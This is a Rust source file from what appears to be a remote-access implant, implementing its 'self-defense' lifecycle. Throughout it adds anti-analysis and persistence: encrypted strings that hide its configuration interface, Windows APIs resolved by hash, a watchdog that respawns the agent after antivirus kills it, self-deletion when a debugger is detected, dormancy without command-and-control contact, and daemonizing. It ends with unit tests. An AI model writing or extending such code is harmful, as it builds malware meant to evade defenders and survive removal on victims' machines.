// src/agent/selfdefense.rs
//
// Self-defense and instance supervision for the agent core:
// - LifecycleConfig: runtime env configuration (RCM_*) with fail-fast
// parsing - a malformed value aborts startup naming the offending
// variable instead of silently falling back to a default.
// - Single-instance gate (named mutex on Windows, flock pidfile on
// Linux) with a relaunch-retry window so a persistence-triggered
// relaunch does not race a still-exiting previous instance.
// - Watchdog supervisor (opt-in): a parent process respawns the agent
// when it dies unexpectedly - fork/waitpid on Linux, a respawned
// child process on Windows.
//
// BLUF: only the single-instance gate is on by default; watchdog,
// self-delete-on-detection, dormancy-on-boot and daemonize are opt-in.

use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Runtime env configuration ──────────────────────────────────────────
//
// Every variable is optional; when present it must parse cleanly or
// startup fails fast. Validation happens ONCE (OnceLock) so the
// pre-runtime bootstrap (client.rs) and the agent loop (agent/mod.rs)
// observe the same value.

// The env-var names are aes_str!-encrypted at rest so the agent binary
// carries no plaintext "RCM_*" interface; each accessor decrypts on call.
pub fn env_single_instance() -> String { aes_str!("RCM_SINGLE_INSTANCE") }
pub fn env_gate_window_ms() -> String { aes_str!("RCM_GATE_RETRY_WINDOW_MS") }
pub fn env_gate_interval_ms() -> String { aes_str!("RCM_GATE_RETRY_INTERVAL_MS") }
pub fn env_watchdog() -> String { aes_str!("RCM_WATCHDOG") }
pub fn env_watchdog_respawn_ms() -> String { aes_str!("RCM_WATCHDOG_RESPAWN_MS") }
pub fn env_watchdog_max_respawns() -> String { aes_str!("RCM_WATCHDOG_MAX_RESPAWNS") }
pub fn env_watchdog_child() -> String { aes_str!("RCM_WATCHDOG_CHILD") }
pub fn env_self_delete() -> String { aes_str!("RCM_SELF_DELETE_ON_DETECTION") }
pub fn env_anti_debug() -> String { aes_str!("RCM_ANTI_DEBUG") }
pub fn env_dormancy_until() -> String { aes_str!("RCM_DORMANCY_UNTIL") }
pub fn env_dormancy_wake_file() -> String { aes_str!("RCM_DORMANCY_WAKE_FILE") }
pub fn env_daemonize() -> String { aes_str!("RCM_DAEMONIZE") }

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LifecycleConfig {
    /// Single-instance gate (named mutex / flock pidfile). Default true.
    pub single_instance: bool,
    /// Total window in which gate acquisition is retried (ms). Covers
    /// persistence relaunches that overlap a previous instance shutdown.
    pub gate_retry_window_ms: u64,
    /// Delay between gate acquisition attempts (ms).
    pub gate_retry_interval_ms: u64,
    /// Watchdog supervisor. Default false (opt-in).
    pub watchdog: bool,
    /// Delay before respawning a dead agent (ms).
    pub watchdog_respawn_delay_ms: u64,
    /// Respawn budget; 0 = unlimited.
    pub watchdog_max_respawns: u32,
    /// Delete the binary and exit when the anti-debug battery trips.
    /// Default false - detection falls back to the decoy exit.
    pub self_delete_on_detection: bool,
    /// Run the anti-debug battery at startup. Default false.
    pub anti_debug_battery: bool,
    /// Sleep without any C2 contact until this unix timestamp.
    pub dormancy_until: Option<i64>,
    /// Optional file path whose appearance ends a dormancy early.
    pub dormancy_wake_file: Option<String>,
    /// Detach from the controlling terminal at startup (Linux only).
    pub daemonize: bool,
}

impl Default for LifecycleConfig {
    fn default() -> Self {
        Self {
            single_instance: true,
            gate_retry_window_ms: 30_000,
            gate_retry_interval_ms: 2_000,
            watchdog: false,
            watchdog_respawn_delay_ms: 3_000,
            watchdog_max_respawns: 5,
            self_delete_on_detection: false,
            anti_debug_battery: false,
            dormancy_until: None,
            dormancy_wake_file: None,
            daemonize: false,
        }
    }
}

/// Strict boolean parse: 1/true/yes/on and 0/false/no/off. Anything else
/// is an error - silent truthiness hides operator typos.
fn parse_bool(name: &str, raw: &str) -> Result<bool, String> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "1" | "true" | "yes" | "on" => Ok(true),
        "0" | "false" | "no" | "off" => Ok(false),
        other => Err(format!(
            "{}: invalid boolean '{}' (use 1/0, true/false, yes/no, on/off)",
            name, other
        )),
    }
}

/// Strict integer parse with inclusive range check.
fn parse_ranged_u64(name: &str, raw: &str, min: u64, max: u64) -> Result<u64, String> {
    let v: u64 = raw.trim().parse().map_err(|_| format!(
        "{}: '{}' is not an unsigned integer", name, raw.trim()
    ))?;
    if v < min || v > max {
        return Err(format!("{}: {} out of range {}..={}", name, v, min, max));
    }
    Ok(v)
}

impl LifecycleConfig {
    /// Build from an arbitrary lookup function. Kept generic so tests do
    /// not mutate the process environment (unsafe under parallel tests).
    pub fn from_map(get: impl Fn(&str) -> Option<String>) -> Result<Self, String> {
        let mut cfg = Self::default();

        if let Some(v) = get(&env_single_instance()) {
            cfg.single_instance = parse_bool(&env_single_instance(), &v)?;
        }
        if let Some(v) = get(&env_gate_window_ms()) {
            cfg.gate_retry_window_ms = parse_ranged_u64(&env_gate_window_ms(), &v, 0, 600_000)?;
        }
        if let Some(v) = get(&env_gate_interval_ms()) {
            cfg.gate_retry_interval_ms = parse_ranged_u64(&env_gate_interval_ms(), &v, 100, 60_000)?;
        }
        if cfg.gate_retry_interval_ms > cfg.gate_retry_window_ms && cfg.gate_retry_window_ms > 0 {
            return Err(format!(
                "{}: interval {} ms exceeds window {} ms",
                &env_gate_interval_ms(), cfg.gate_retry_interval_ms, cfg.gate_retry_window_ms
            ));
        }
        if let Some(v) = get(&env_watchdog()) {
            cfg.watchdog = parse_bool(&env_watchdog(), &v)?;
        }
        if let Some(v) = get(&env_watchdog_respawn_ms()) {
            cfg.watchdog_respawn_delay_ms = parse_ranged_u64(&env_watchdog_respawn_ms(), &v, 100, 600_000)?;
        }
        if let Some(v) = get(&env_watchdog_max_respawns()) {
            cfg.watchdog_max_respawns = parse_ranged_u64(&env_watchdog_max_respawns(), &v, 0, 10_000)? as u32;
        }
        if let Some(v) = get(&env_self_delete()) {
            cfg.self_delete_on_detection = parse_bool(&env_self_delete(), &v)?;
        }
        // Build-baked default: the builder's --self-delete-on-detection
        // flag exports RCM_SELF_DELETE_ON_DETECTION=1 into the agent's
        // compile environment (mirroring --allow-vm / RCM_AGENT_ALLOW_VM);
        // a runtime env var of the same name overrides the baked value.
        if option_env!("RCM_SELF_DELETE_ON_DETECTION").map_or(false, |v| v == "1") && get(&env_self_delete()).is_none() {
            cfg.self_delete_on_detection = true;
        }
        if let Some(v) = get(&env_anti_debug()) {
            cfg.anti_debug_battery = parse_bool(&env_anti_debug(), &v)?;
        }
        if let Some(v) = get(&env_dormancy_until()) {
            let ts: i64 = v.trim().parse().map_err(|_| format!(
                "{}: '{}' is not a unix timestamp", &env_dormancy_until(), v.trim()
            ))?;
            if ts <= 0 {
                return Err(format!("{}: timestamp must be > 0", env_dormancy_until()));
            }
            cfg.dormancy_until = Some(ts);
        }
        if let Some(v) = get(&env_dormancy_wake_file()) {
            let v = v.trim().to_string();
            if v.is_empty() {
                return Err(format!("{}: wake file path must not be empty", env_dormancy_wake_file()));
            }
            cfg.dormancy_wake_file = Some(v);
        }
        if let Some(v) = get(&env_daemonize()) {
            cfg.daemonize = parse_bool(&env_daemonize(), &v)?;
        }
        Ok(cfg)
    }

    /// Build from the process environment.
    pub fn from_env() -> Result<Self, String> {
        Self::from_map(|k| std::env::var(k).ok())
    }
}

/// Process-wide config, parsed once. Stored as a Result so a parse error
/// survives until the first consumer can report it.
static LIFECYCLE_CONFIG: std::sync::OnceLock<Result<LifecycleConfig, String>> = std::sync::OnceLock::new();

pub fn lifecycle_config() -> &'static Result<LifecycleConfig, String> {
    LIFECYCLE_CONFIG.get_or_init(LifecycleConfig::from_env)
}

// ── Single-instance gate ───────────────────────────────────────────────
//
// Windows: named mutex in the Global namespace (visible across sessions).
// Linux: advisory flock on a pidfile under the state/tmp directory -
// flock releases automatically when the holder dies, so a stale pidfile
// never blocks a relaunch (unlike PID-content checks).
//
// Gate name derives from the build id so different builds on one host do
// not collide, while two copies of the SAME build do.

/// Sanitize a build id into a stable gate tag ([A-Za-z0-9], max 16 chars).
pub fn gate_tag(build_id: &str) -> String {
    let tag: String = build_id
        .chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .take(16)
        .collect();
    if tag.is_empty() { aes_str!("default") } else { tag }
}

/// Mutex object name (Windows) for this build.
pub fn gate_mutex_name(build_id: &str) -> String {
    format!("{}{}", aes_str!("Global\\RCM-Gate-"), gate_tag(build_id))
}

/// Pidfile path (Linux) for this build. Uses the same tag as the mutex so
/// cross-platform docs can refer to one name.
pub fn gate_pidfile_path(build_id: &str) -> std::path::PathBuf {
    let base = std::env::var(aes_str!("TMPDIR").as_str())
        .map(std::path::PathBuf::from)
        .unwrap_or_else(|_| std::path::PathBuf::from(aes_str!("/tmp")));
    base.join(format!("{}{}", aes_str!(".rcm-gate-"), gate_tag(build_id)))
}

pub enum GateOutcome {
    /// Gate held; the guard must stay alive for the process lifetime.
    Acquired(GateGuard),
    /// Another instance of this build holds the gate.
    HeldByOther,
}

/// RAII handle for the held gate. Dropping releases it.
pub struct GateGuard {
    #[cfg(target_os = "windows")]
    handle: isize,
    #[cfg(all(unix, not(target_os = "windows")))]
    _file: std::fs::File,
    name: String,
}

impl GateGuard {
    pub fn name(&self) -> &str { &self.name }
}

#[cfg(target_os = "windows")]
impl Drop for GateGuard {
    fn drop(&mut self) {
        unsafe {
            type CloseHandle = unsafe extern "system" fn(isize) -> i32;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CloseHandle")));
            if p == 0 { return; } // unresolved: leak the handle rather than call null
            let f: CloseHandle = std::mem::transmute(p);
            let _ = f(self.handle);
        }
    }
}

/// One acquisition attempt. Non-blocking.
pub fn try_acquire_gate(build_id: &str) -> Result<GateOutcome, String> {
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::ffi::OsStrExt;
        let name = gate_mutex_name(build_id);
        let wide: Vec<u16> = std::ffi::OsStr::new(&name)
            .encode_wide()
            .chain(std::iter::once(0))
            .collect();
        unsafe {
            type CreateMutexW = unsafe extern "system" fn(*const u8, i32, *const u16) -> isize;
            type GetLastError = unsafe extern "system" fn() -> u32;
            type SetLastError = unsafe extern "system" fn(u32);
            type CloseHandle = unsafe extern "system" fn(isize) -> i32;
            static P_CREATE: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_ERR: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_SETERR: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_CLOSE: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p_create = *P_CREATE.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateMutexW")));
            let p_err = *P_ERR.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetLastError")));
            let p_seterr = *P_SETERR.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SetLastError")));
            let p_close = *P_CLOSE.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CloseHandle")));
            if p_create == 0 || p_err == 0 || p_seterr == 0 {
                return Err(aes_str!("gate: could not resolve CreateMutexW"));
            }
            let create: CreateMutexW = std::mem::transmute(p_create);
            let last_error: GetLastError = std::mem::transmute(p_err);
            let set_last_error: SetLastError = std::mem::transmute(p_seterr);
            // CreateMutexW only SETS the last error when the named mutex
            // already exists; on a fresh creation the last error keeps
            // whatever value an earlier API call left behind. Agents whose
            // startup sequence happened to leave ERROR_ALREADY_EXISTS (183)
            // falsely reported the gate as held and exited immediately.
            // Zero the last error first so the check below is authoritative.
            set_last_error(0);
            let h = create(std::ptr::null(), 0, wide.as_ptr());
            const ERROR_ALREADY_EXISTS: u32 = 183;
            if h == 0 {
                return Err(format!("{} ({})", aes_str!("gate: CreateMutexW failed"), last_error()));
            }
            if last_error() == ERROR_ALREADY_EXISTS {
                if p_close != 0 {
                    let close: CloseHandle = std::mem::transmute(p_close);
                    let _ = close(h);
                }
                return Ok(GateOutcome::HeldByOther);
            }
            Ok(GateOutcome::Acquired(GateGuard { handle: h, name }))
        }
    }
    #[cfg(all(unix, not(target_os = "windows")))]
    {
        let path = gate_pidfile_path(build_id);
        let name = path.display().to_string();
        let file = std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .open(&path)
            .map_err(|e| format!("{} {}: {}", aes_str!("gate: open"), name, e))?;
        let rc = unsafe { libc::flock(std::os::unix::io::AsRawFd::as_raw_fd(&file), libc::LOCK_EX | libc::LOCK_NB) };
        if rc != 0 {
            let err = std::io::Error::last_os_error();
            return match err.raw_os_error() {
                Some(code) if code == libc::EWOULDBLOCK => Ok(GateOutcome::HeldByOther),
                _ => Err(format!("{}: {}", aes_str!("gate: flock failed"), err)),
            };
        }
        // Record our pid for operator diagnostics; the lock itself is the gate.
        use std::io::Write;
        let mut f = &file;
        let _ = f.set_len(0);
        let _ = writeln!(f, "{}", std::process::id());
        Ok(GateOutcome::Acquired(GateGuard { _file: file, name }))
    }
    #[cfg(not(any(target_os = "windows", unix)))]
    {
        // No gate primitive on this platform: succeed with a no-op guard
        // rather than blocking the agent outright.
        Ok(GateOutcome::Acquired(GateGuard { name: gate_tag(build_id) }))
    }
}

/// Attempt times (ms since start) for the retry policy: attempt at 0 and
/// then every `interval_ms` until the window closes. Empty window = a
/// single attempt at 0. Pure, unit-tested.
pub fn gate_attempt_times(window_ms: u64, interval_ms: u64) -> Vec<u64> {
    let interval = interval_ms.max(1);
    let mut times = vec![0u64];
    let mut t = interval;
    while t < window_ms {
        times.push(t);
        t += interval;
    }
    times
}

/// Acquire the gate honoring the relaunch-retry window. Returns
/// HeldByOther only after every attempt in the window failed.
pub fn acquire_gate_with_retry(build_id: &str, cfg: &LifecycleConfig) -> Result<GateOutcome, String> {
    let times = gate_attempt_times(cfg.gate_retry_window_ms, cfg.gate_retry_interval_ms);
    let mut last_err: Option<String> = None;
    for (i, t) in times.iter().enumerate() {
        if i > 0 {
            let prev = times[i - 1];
            std::thread::sleep(std::time::Duration::from_millis(t - prev));
        }
        match try_acquire_gate(build_id) {
            Ok(outcome) => return Ok(outcome),
            Err(e) => last_err = Some(e),
        }
    }
    // Hard errors (not contention) are surfaced after the window so a
    // transient failure mode cannot hide behind the retry loop.
    match last_err {
        Some(e) => Err(e),
        None => Ok(GateOutcome::HeldByOther),
    }
}

/// Startup integration: acquire the gate if enabled. Returns the guard to
/// hold for the process lifetime, Ok(None) when the gate is disabled, and
/// Err(HeldByOther marker) when another instance owns it - the caller
/// exits quietly in that case (duplicate instance is not an error).
pub enum GateStartup {
    Held(GateGuard),
    Disabled,
    DuplicateInstance,
}

pub fn acquire_single_instance(cfg: &LifecycleConfig, build_id: &str) -> Result<GateStartup, String> {
    if !cfg.single_instance {
        return Ok(GateStartup::Disabled);
    }
    match acquire_gate_with_retry(build_id, cfg)? {
        GateOutcome::Acquired(g) => {
            let _ = HELD_GATE_NAME.set(g.name().to_string());
            Ok(GateStartup::Held(g))
        }
        GateOutcome::HeldByOther => Ok(GateStartup::DuplicateInstance),
    }
}

/// Name of the gate this process holds (set once at acquisition).
static HELD_GATE_NAME: std::sync::OnceLock<String> = std::sync::OnceLock::new();

pub fn held_gate_name() -> Option<&'static str> {
    HELD_GATE_NAME.get().map(|s| s.as_str())
}

/// Operator-facing lifecycle status (gate:, watchdog, self-delete flags).
/// Consumed by the `gate:status` command.
pub fn status_report() -> String {
    let mut lines = vec![aes_str!("=== lifecycle / self-defense status ===")];
    match lifecycle_config() {
        Ok(cfg) => {
            lines.push(format!("{}: {}", aes_str!("single_instance"), cfg.single_instance));
            let gate = match held_gate_name() {
                Some(n) => n.to_string(),
                None => aes_str!("not held"),
            };
            lines.push(format!("{}: {}", aes_str!("gate"), gate));
            lines.push(format!(
                "{}: {}{}",
                aes_str!("watchdog"),
                if cfg.watchdog { aes_str!("enabled") } else { aes_str!("disabled") },
                if is_watchdog_child() { aes_str!(" (supervised child)") } else { String::new() }
            ));
            lines.push(format!(
                "{}: {}",
                aes_str!("anti_debug_battery"),
                if cfg.anti_debug_battery { aes_str!("on") } else { aes_str!("off") }
            ));
            lines.push(format!(
                "{}: {}",
                aes_str!("self_delete_on_detection"),
                if cfg.self_delete_on_detection { aes_str!("ARMED") } else { aes_str!("off") }
            ));
        }
        Err(e) => lines.push(format!("{}: {}", aes_str!("config error"), e)),
    }
    lines.join("\n")
}

// ── Watchdog supervisor (opt-in) ───────────────────────────────────────
//
// The watchdog runs BEFORE the tokio runtime exists (client.rs calls
// bootstrap_pre_runtime() first): the supervisor forks/spawns the real
// agent as a child and simply waits. If the child dies with a non-zero
// status (killed by AV, crash, OOM) it is respawned after a delay, up to
// the respawn budget (0 = unlimited). A clean exit(0) - the `exit`
// command, sys:die, a guardrail decoy - stops supervision deliberately:
// respawning an intentionally dead agent would fight the operator.
//
// The child is marked with RCM_WATCHDOG_CHILD=1 so a supervised child
// never starts its own supervisor (no fork bomb).

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SupervisorDecision {
    /// RCM_WATCHDOG off: run the agent directly.
    Disabled,
    /// We are the supervised child (or supervision impossible): run agent.
    RunAgent,
    /// Become the supervisor; do not run agent logic in this process.
    Supervise,
}

pub fn decide_supervisor(watchdog_enabled: bool, is_watchdog_child: bool) -> SupervisorDecision {
    if !watchdog_enabled { return SupervisorDecision::Disabled; }
    if is_watchdog_child { return SupervisorDecision::RunAgent; }
    SupervisorDecision::Supervise
}

pub fn is_watchdog_child() -> bool {
    std::env::var(env_watchdog_child()).map(|v| v == "1").unwrap_or(false)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum WatchdogVerdict {
    /// Child exited intentionally (status 0) or the budget is spent.
    StopSupervising,
    /// Child died unexpectedly: respawn after the configured delay.
    Respawn,
}

/// Pure policy. `exit_code` is None when the child was killed by a signal
/// (or the status could not be read) - that always counts as unexpected.
pub fn watchdog_verdict(exit_code: Option<i32>, respawns_done: u32, max_respawns: u32) -> WatchdogVerdict {
    if exit_code == Some(0) {
        return WatchdogVerdict::StopSupervising;
    }
    if max_respawns != 0 && respawns_done >= max_respawns {
        return WatchdogVerdict::StopSupervising;
    }
    WatchdogVerdict::Respawn
}

/// Run the supervisor loop. Returns only in the child process (caller
/// then continues into the agent); the supervisor process never returns -
/// it exits with the child's final status when supervision stops.
#[cfg(unix)]
pub fn supervise(cfg: &LifecycleConfig) -> Result<(), String> {
    let mut respawns: u32 = 0;
    loop {
        let pid = unsafe { libc::fork() };
        if pid < 0 {
            return Err(format!("{} ({})", aes_str!("watchdog: fork failed"), std::io::Error::last_os_error()));
        }
        if pid == 0 {
            // Child: mark and return - the caller continues into the agent.
            std::env::set_var(env_watchdog_child(), "1");
            return Ok(());
        }
        // Parent: reap and judge.
        let mut status: i32 = 0;
        let rc = unsafe { libc::waitpid(pid, &mut status as *mut i32, 0) };
        // WIFEXITED/WEXITSTATUS by hand (libc crate does not export the
        // C macros): on unix wait status, exited iff (status & 0x7f) == 0,
        // exit code in bits 8..15. Signal death yields None.
        let exit_code = if rc < 0 {
            None
        } else if (status & 0x7f) == 0 {
            Some((status >> 8) & 0xff)
        } else {
            None
        };
        if exit_code.is_none() && rc >= 0 { respawns = respawns.saturating_add(1); }
        if exit_code.map_or(false, |c| c != 0) { respawns = respawns.saturating_add(1); }
        match watchdog_verdict(exit_code, respawns, cfg.watchdog_max_respawns) {
            WatchdogVerdict::StopSupervising => {
                std::process::exit(exit_code.unwrap_or(1));
            }
            WatchdogVerdict::Respawn => {
                std::thread::sleep(std::time::Duration::from_millis(cfg.watchdog_respawn_delay_ms));
            }
        }
    }
}

/// Windows supervisor: respawn our own image with the child marker env.
/// CreateProcess keeps a real parent/child pair (unlike fork), so the
/// supervisor waits on the child handle.
#[cfg(target_os = "windows")]
pub fn supervise(cfg: &LifecycleConfig) -> Result<(), String> {
    let exe = std::env::current_exe()
        .map_err(|e| format!("{}: {}", aes_str!("watchdog: current_exe"), e))?;
    let args: Vec<String> = std::env::args().skip(1).collect();
    let mut respawns: u32 = 0;
    loop {
        let mut child = std::process::Command::new(&exe)
            .args(&args)
            .env(env_watchdog_child(), "1")
            .spawn()
            .map_err(|e| format!("{}: {}", aes_str!("watchdog: spawn failed"), e))?;
        let status = child.wait()
            .map_err(|e| format!("{}: {}", aes_str!("watchdog: wait failed"), e))?;
        let exit_code = status.code();
        if exit_code.map_or(true, |c| c != 0) { respawns = respawns.saturating_add(1); }
        match watchdog_verdict(exit_code, respawns, cfg.watchdog_max_respawns) {
            WatchdogVerdict::StopSupervising => {
                std::process::exit(exit_code.unwrap_or(1));
            }
            WatchdogVerdict::Respawn => {
                std::thread::sleep(std::time::Duration::from_millis(cfg.watchdog_respawn_delay_ms));
            }
        }
    }
}

#[cfg(not(any(unix, target_os = "windows")))]
pub fn supervise(_cfg: &LifecycleConfig) -> Result<(), String> {
    Err(aes_str!("watchdog: unsupported platform"))
}

/// Pre-runtime bootstrap. MUST run before the tokio runtime and any
/// worker threads exist (client.rs calls this first): daemonize and the
/// unix watchdog both fork, and forking a multi-threaded runtime is not
/// survivable. Returns only in the process that should run the agent.
pub fn bootstrap_pre_runtime() -> Result<(), String> {
    let cfg = match lifecycle_config() {
        Ok(c) => c,
        Err(e) => return Err(e.clone()),
    };

    #[cfg(target_os = "linux")]
    if cfg.daemonize {
        crate::agent::lifecycle::daemonize()?;
    }

    match decide_supervisor(cfg.watchdog, is_watchdog_child()) {
        SupervisorDecision::Supervise => supervise(cfg),
        _ => Ok(()),
    }
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    fn env_map(pairs: &[(&str, &str)]) -> HashMap<String, String> {
        pairs.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect()
    }

    fn cfg_from(map: HashMap<String, String>) -> Result<LifecycleConfig, String> {
        LifecycleConfig::from_map(move |k| map.get(k).cloned())
    }

    // ── env parsing: defaults and fail-fast ─────────────────────────────

    #[test]
    fn defaults_when_no_env() {
        let cfg = cfg_from(HashMap::new()).unwrap();
        assert_eq!(cfg, LifecycleConfig::default());
        assert!(cfg.single_instance);
        assert!(!cfg.watchdog);
        assert!(!cfg.self_delete_on_detection);
        assert!(!cfg.daemonize);
        assert!(cfg.dormancy_until.is_none());
    }

    #[test]
    fn bool_forms_parse() {
        for (raw, want) in [
            ("1", true), ("true", true), ("YES", true), ("on", true),
            ("0", false), ("false", false), ("No", false), ("off", false),
        ] {
            let m = env_map(&[(&env_watchdog(), raw)]);
            assert_eq!(cfg_from(m).unwrap().watchdog, want, "raw={raw}");
        }
    }

    #[test]
    fn invalid_bool_fails_fast() {
        let m = env_map(&[(&env_watchdog(), "maybe")]);
        let e = cfg_from(m).unwrap_err();
        assert!(e.contains(&env_watchdog()), "error names the variable: {e}");
    }

    #[test]
    fn out_of_range_values_fail_fast() {
        let m = env_map(&[(&env_gate_window_ms(), "99999999")]);
        assert!(cfg_from(m).unwrap_err().contains(&env_gate_window_ms()));
        let m = env_map(&[(&env_gate_interval_ms(), "5")]);
        assert!(cfg_from(m).unwrap_err().contains(&env_gate_interval_ms()));
    }

    #[test]
    fn interval_above_window_fails_fast() {
        let m = env_map(&[(&env_gate_window_ms(), "1000"), (&env_gate_interval_ms(), "5000")]);
        let e = cfg_from(m).unwrap_err();
        assert!(e.contains(&env_gate_interval_ms()), "got: {e}");
    }

    #[test]
    fn dormancy_until_parses_and_validates() {
        let m = env_map(&[(&env_dormancy_until(), "1893456000")]);
        assert_eq!(cfg_from(m).unwrap().dormancy_until, Some(1893456000));
        let m = env_map(&[(&env_dormancy_until(), "-5")]);
        assert!(cfg_from(m).unwrap_err().contains(&env_dormancy_until()));
        let m = env_map(&[(&env_dormancy_until(), "tomorrow")]);
        assert!(cfg_from(m).unwrap_err().contains(&env_dormancy_until()));
    }

    #[test]
    fn wake_file_must_not_be_empty() {
        let m = env_map(&[(&env_dormancy_wake_file(), "   ")]);
        assert!(cfg_from(m).unwrap_err().contains(&env_dormancy_wake_file()));
        let m = env_map(&[(&env_dormancy_wake_file(), "/tmp/wake")]);
        assert_eq!(cfg_from(m).unwrap().dormancy_wake_file.as_deref(), Some("/tmp/wake"));
    }

    // ── gate naming / retry policy ──────────────────────────────────────

    #[test]
    fn gate_tag_sanitizes_and_caps() {
        assert_eq!(gate_tag("ab64-0ff6-2efd"), "ab640ff62efd");
        assert_eq!(gate_tag(""), "default");
        assert_eq!(gate_tag("0123456789abcdefXYZ-extra").len(), 16);
    }

    #[test]
    fn gate_mutex_name_is_global_and_stable() {
        let n = gate_mutex_name("ab640ff6-2efd-493b-8fa0-b27d2e06b978");
        assert!(n.starts_with("Global\\RCM-Gate-"));
        assert!(n.contains("ab640ff62efd493b"));
        assert_eq!(n, gate_mutex_name("ab640ff6-2efd-493b-8fa0-b27d2e06b978"));
    }

    #[test]
    fn gate_attempt_times_policy() {
        // Window 0: exactly one attempt at t=0 (no retry).
        assert_eq!(gate_attempt_times(0, 2000), vec![0]);
        // Window 30000 / interval 2000: attempts at 0,2000,...,28000.
        let times = gate_attempt_times(30_000, 2_000);
        assert_eq!(times.first(), Some(&0));
        assert_eq!(times.len(), 15);
        assert!(times.iter().all(|t| *t < 30_000));
        // Interval larger than window: single attempt.
        assert_eq!(gate_attempt_times(1000, 5000), vec![0]);
        // Zero interval is clamped, never an infinite loop.
        assert_eq!(gate_attempt_times(10, 0), vec![0, 1, 2, 3, 4, 5, 6, 7, 8, 9]);
    }

    #[cfg(all(unix, not(target_os = "windows")))]
    #[test]
    fn linux_gate_blocks_second_holder_and_releases() {
        let id = format!("test-gate-{}", std::process::id());
        let g1 = match try_acquire_gate(&id).unwrap() {
            GateOutcome::Acquired(g) => g,
            GateOutcome::HeldByOther => panic!("fresh gate must be free"),
        };
        // Second acquisition while held -> HeldByOther.
        match try_acquire_gate(&id).unwrap() {
            GateOutcome::HeldByOther => {}
            GateOutcome::Acquired(_) => panic!("held gate must block a second holder"),
        }
        // flock is per open-file-description: a forked child inheriting the
        // fd keeps the gate; dropping our copy releases OUR handle. Verify
        // re-acquisition works after drop.
        drop(g1);
        match try_acquire_gate(&id).unwrap() {
            GateOutcome::Acquired(_) => {}
            GateOutcome::HeldByOther => panic!("dropped gate must be acquirable"),
        }
        let _ = std::fs::remove_file(gate_pidfile_path(&id));
    }

    // ── watchdog policy decisions ───────────────────────────────────────

    #[test]
    fn supervisor_decision_table() {
        assert_eq!(decide_supervisor(false, false), SupervisorDecision::Disabled);
        assert_eq!(decide_supervisor(false, true), SupervisorDecision::Disabled);
        assert_eq!(decide_supervisor(true, true), SupervisorDecision::RunAgent);
        assert_eq!(decide_supervisor(true, false), SupervisorDecision::Supervise);
    }

    #[test]
    fn watchdog_verdict_table() {
        // Clean exit stops supervision regardless of budget.
        assert_eq!(watchdog_verdict(Some(0), 0, 5), WatchdogVerdict::StopSupervising);
        assert_eq!(watchdog_verdict(Some(0), 100, 0), WatchdogVerdict::StopSupervising);
        // Non-zero exit respawns while budget remains.
        assert_eq!(watchdog_verdict(Some(1), 0, 5), WatchdogVerdict::Respawn);
        assert_eq!(watchdog_verdict(Some(1), 4, 5), WatchdogVerdict::Respawn);
        assert_eq!(watchdog_verdict(Some(1), 5, 5), WatchdogVerdict::StopSupervising);
        // Signal death (None) respawns; budget 0 = unlimited.
        assert_eq!(watchdog_verdict(None, 0, 5), WatchdogVerdict::Respawn);
        assert_eq!(watchdog_verdict(None, 10_000, 0), WatchdogVerdict::Respawn);
        assert_eq!(watchdog_verdict(None, 5, 5), WatchdogVerdict::StopSupervising);
    }
}
